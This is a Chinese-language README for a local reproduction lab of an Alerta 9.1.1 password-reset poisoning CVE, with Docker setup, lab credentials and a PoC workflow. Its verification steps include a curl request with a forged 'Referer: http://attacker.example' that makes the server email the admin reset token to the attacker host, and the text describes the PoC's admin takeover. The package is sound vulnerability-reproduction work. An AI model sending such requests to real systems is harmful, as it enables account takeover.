# Alerta 9.1.1 —— 复现镜像 + CVE-2026-158241 复现交付

本目录是交付根目录：一个 Alerta **9.1.1** 通用复现镜像（`role=repro`，单容器内并排跑 9.1.1 与 9.1.2
两个实例 + 一个 lab 邮件收件池），以及 CVE-2026-158241
（CWE-640 弱密码找回：未认证 `POST /auth/forgot` 用伪造 `Referer` 头让 `send_password_reset()`
把有效重置 token 嵌入指向攻击者主机的链接，受害者点击即泄露 token，可重置口令接管账号含管理员）的
PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-158241.md`
- PoC：`poc/cve-2026-158241.py`；证据：`evidence/CVE-2026-158241.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-158241-nvd-candidates.md`

## 镜像

- 交付镜像 tag：`alerta:9.1.1`；digest：`sha256:7d2fb17f11e538495ce788bd25231e0b335ced90c013cd70e4719375fe06c37c`
- 交付 tar：项目根 `*.tar`（`tar_bytes=638545920`，`tar_sha256=845647c3d161ef8706ce9da55c9050e1336172c46876aefa9963ce369af084e2`；
  以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）
- 构建：`docker.1ms.run/library/python:3.12-slim` + apt 安装 PostgreSQL + 两个独立 venv：
  - `/opt/alerta-911` = `alerta-server==9.1.1`（**受影响**）+ `psycopg2-binary==2.9.13`
  - `/opt/alerta-912` = `alerta-server==9.1.2`（**上游修复版，对照**）+ `psycopg2-binary==2.9.13`
- 构建文件（Dockerfile / entrypoint / 配置 / 邮件收件池脚本）已归档到兄弟目录 `alerta_9.1.1_build/`
  （不在交付目录内）。
- 镜像本身不含私有前缀；tar 与镜像名按原样导入即可。

## 导入镜像

```bash
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^alerta:9\.1\.1$' | head -1)
echo "$IMG"                                  # alerta:9.1.1
sha256sum *.tar                              # 与 MANIFEST.json 的 tar_sha256 / tar_bytes 对照
docker image inspect alerta:9.1.1 --format '{{.Id}}'   # 与 MANIFEST.json 的 image.digest 对照
```

## 启动

```bash
docker run -d --name alerta_158241 \
  -p 127.0.0.1:28080:8080 \
  -p 127.0.0.1:28081:8081 \
  -p 127.0.0.1:28082:8082 \
  alerta:9.1.1
# 等就绪（约 10–25 秒：PostgreSQL initdb + 两个 alerta 实例 + seed）
for i in $(seq 1 60); do docker logs alerta_158241 2>&1 | grep -q 'lab ready' && break; sleep 2; done
docker logs alerta_158241 | tail -3
docker port alerta_158241   # 8080 -> 127.0.0.1:28080, 8081 -> 127.0.0.1:28081, 8082 -> 127.0.0.1:28082
```

容器内端口：

| 端口 | 作用 |
|---|---|
| 8080 | **alerta-server 9.1.1**（受影响，PoC 的 `--target`） |
| 8081 | **alerta-server 9.1.2**（上游修复版，同配置对照；PoC 自动用 target 端口 +1） |
| 8082 | lab 邮件收件池 HTTP API（`GET /messages`、`POST /messages/clear`、`GET /health`）；SMTP 收件在容器内 `127.0.0.1:1025`，不对外发布 |

两个实例配置相同（`/etc/alertad-911.conf` / `/etc/alertad-912.conf`，由 `ALERTA_SVR_CONF_FILE` 指定），
各自独立的 PostgreSQL 数据库（`alerta911` / `alerta912`）：

```
DATABASE_URL = 'postgres://postgres@127.0.0.1:5432/alerta911'   # 912 实例为 alerta912
SECRET_KEY = 'alerta-lab-secret-key-911-158241'                 # 912 实例为 ...-912-...
AUTH_REQUIRED = True
AUTH_PROVIDER = 'basic'
ADMIN_USERS = ['admin@alerta.io']
ALLOWED_EMAIL_DOMAINS = ['alerta.io']
SIGNUP_ENABLED = False
SMTP_HOST = '127.0.0.1'
SMTP_PORT = 1025
SMTP_STARTTLS = False
SMTP_USE_SSL = False
MAIL_FROM = 'alerta@alerta.io'
DEBUG = False
DASHBOARD_URL = 'https://alerta.dashboard.example'              # 仅 9.1.2 有此设置
```

启动时自动 seed（两个实例相同，`/usr/local/bin/entrypoint.sh`）：

- 管理员用户 `admin@alerta.io` / 口令 `AdminPassw0rd158241`
- 管理员 API key `alerta-admin-key-158241`（scopes `admin, write, read`；仅作 lab 基线重置用）

**安全提示**：这些口令/密钥是实验用的弱口令，镜像只用于本地复现；不要发布到公网或不可信网络。
默认不要用 `-P`（会发布到宿主所有接口）；本 README 示例都绑定 `127.0.0.1`。`-P` 每次运行端口都不同，
用 `docker port <容器名>` 现查。

## 一键验证

```bash
curl -s --noproxy '*' -o /dev/null -w '9.1.1 anon GET /alerts -> %{http_code}\n' http://127.0.0.1:28080/alerts   # 401
curl -s --noproxy '*' -o /dev/null -w '9.1.2 anon GET /alerts -> %{http_code}\n' http://127.0.0.1:28081/alerts   # 401
curl -s --noproxy '*' http://127.0.0.1:28082/health                                                              # {"status":"ok",...}
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' -H 'Referer: http://attacker.example' \
     -d '{"email":"admin@alerta.io"}' http://127.0.0.1:28080/auth/forgot
curl -s --noproxy '*' http://127.0.0.1:28082/messages | python3 -m json.tool | grep -i reset
# 9.1.1 的邮件里重置链接是 http://attacker.example/reset/<token>（漏洞）；
# 同一请求打到 9.1.2 (28081) 时链接是 https://alerta.dashboard.example/reset/<token>（已修复）
```

复现 CVE-2026-158241（PoC 自带基线重置，可重复运行；会改 9.1.1 实例的管理员口令）：

```bash
python3 poc/cve-2026-158241.py --target http://127.0.0.1:28080
# 末行应为：REPRO_VERDICT: PASS ...
```

一体化抓包 + nonce 绑定 + 校验（需要 dumpcap/tshark，见插件 preflight）：

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-158241.py \
  --project "$PWD" --target http://127.0.0.1:28080 --cve CVE-2026-158241 \
  --capture-filter "tcp port 28080 or tcp port 28081 or tcp port 28082" --iface lo \
  --update-manifest --force
# 末行：REPRO_VERIFY: PASS
```

PoC 说明：

- 开头 `time.sleep(1.0)`、结尾 `time.sleep(1.5)` 用来等 `dumpcap` 附着并让 pcapng 缓冲落盘。
- 抓包过滤同时覆盖 28080（9.1.1）、28081（9.1.2 对照）与 28082（邮件收件池 API），
  **同一份 PCAP 里既有触发流量也有修复版对照流量**；所有请求都带 `X-Repro-Nonce: <REPRO_NONCE>`。
- 邮件收件池是"受害者邮箱"的 lab 替身：PoC 从邮件里读出被注入的链接（真实攻击中受害者点击该链接
  即把同一个 token 送给攻击者主机），随后用这个 token 调 `POST /auth/reset/<token>` 重置管理员口令并登录。

## 已知现象

- 首次启动约 10–25 秒（PostgreSQL `initdb` + 建库 + 两个实例初始化 schema + seed）；日志出现
  `[entrypoint] lab ready: ...` 后即可用。
- 容器重启会复用容器内已建好的数据库与已 seed 数据（seed 幂等：管理员与 API key 已存在则跳过）；
  想回到干净状态请 `docker rm -f` 后重新 `docker run`。
- 9.1.1 被 PoC 打过之后管理员口令变成 `AttackerTakeover-158241`；PoC 下次运行开始时会用管理员
  API key 把口令重置回 `AdminPassw0rd158241`。
- 9.1.1 的 `POST /auth/forgot` 不带 `Referer` 头时会把 `None` 传给 `link()` 并返回 500
  （上游缺陷，与本 CVE 无关，本镜像不依赖它）。9.1.2 对未知邮箱也统一返回 200（防枚举）。
- 扩展检索（`docs/CVE-2026-158241-nvd-candidates.md`）结果见该文档。

## 本环境不展示什么（边界）

- 只验证 `AUTH_PROVIDER='basic'` 路径；LDAP/OIDC/SAML 等未测（`/auth/forgot` 只在 basic 蓝图里）。
- "受害者点击链接"这一步没有真实浏览器：邮件收件池是邮件落点，PoC 从邮件里读出链接并用其中的
  token 完成重置。攻击者主机 `http://attacker.example` 是不可解析的占位域名，PoC 断言邮件里的
  链接确实指向它，而不去访问它。
- 邮件发送走容器内 SMTP 收件池（`127.0.0.1:1025`，无 TLS/鉴权），不是真实邮件服务器。
- 9.1.1 / 9.1.2 在同一容器内并排、共享一个邮件收件池、各自独立数据库；真实部署通常只跑一个版本。
- 镜像为 `role=repro`（普通应用镜像），不是固件/整机仿真镜像。

## 交付文件清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像 digest、tar 校验和、CVE 条目、nonce、PCAP 绑定 |
| `REPORT-CVE-2026-158241.md` | 复现报告（结论、前置条件、环境、步骤、PCAP 逐请求摘要、边界） |
| `poc/cve-2026-158241.py` | PoC（自包含，可重复运行，末行 `REPRO_VERDICT`） |
| `evidence/CVE-2026-158241.pcap` | 真实抓包（见 `SHA256SUMS` / `MAP.tsv`） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | PCAP 校验和与抓包溯源 |
| `docs/CVE-2026-158241-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索结果 |
| `*.tar` | 镜像交付 tar（`docker load -i` 导入） |

## STATUS

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158241 | PASS | 174 | evidence/CVE-2026-158241.pcap | poc/cve-2026-158241.py | REPORT-CVE-2026-158241.md | alerta 9.1.1 POST /auth/forgot with Referer http://attacker.example e-mailed a valid reset link http://attacker.example/reset/<token(58 chars)> to admin@alerta.io; POST /auth/reset/<token> set the admin password, Basic GET /users -> 200 with new password and 401 with old; 9.1.2 same forged Referer e-mailed link on https://alerta.dashboard.example |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
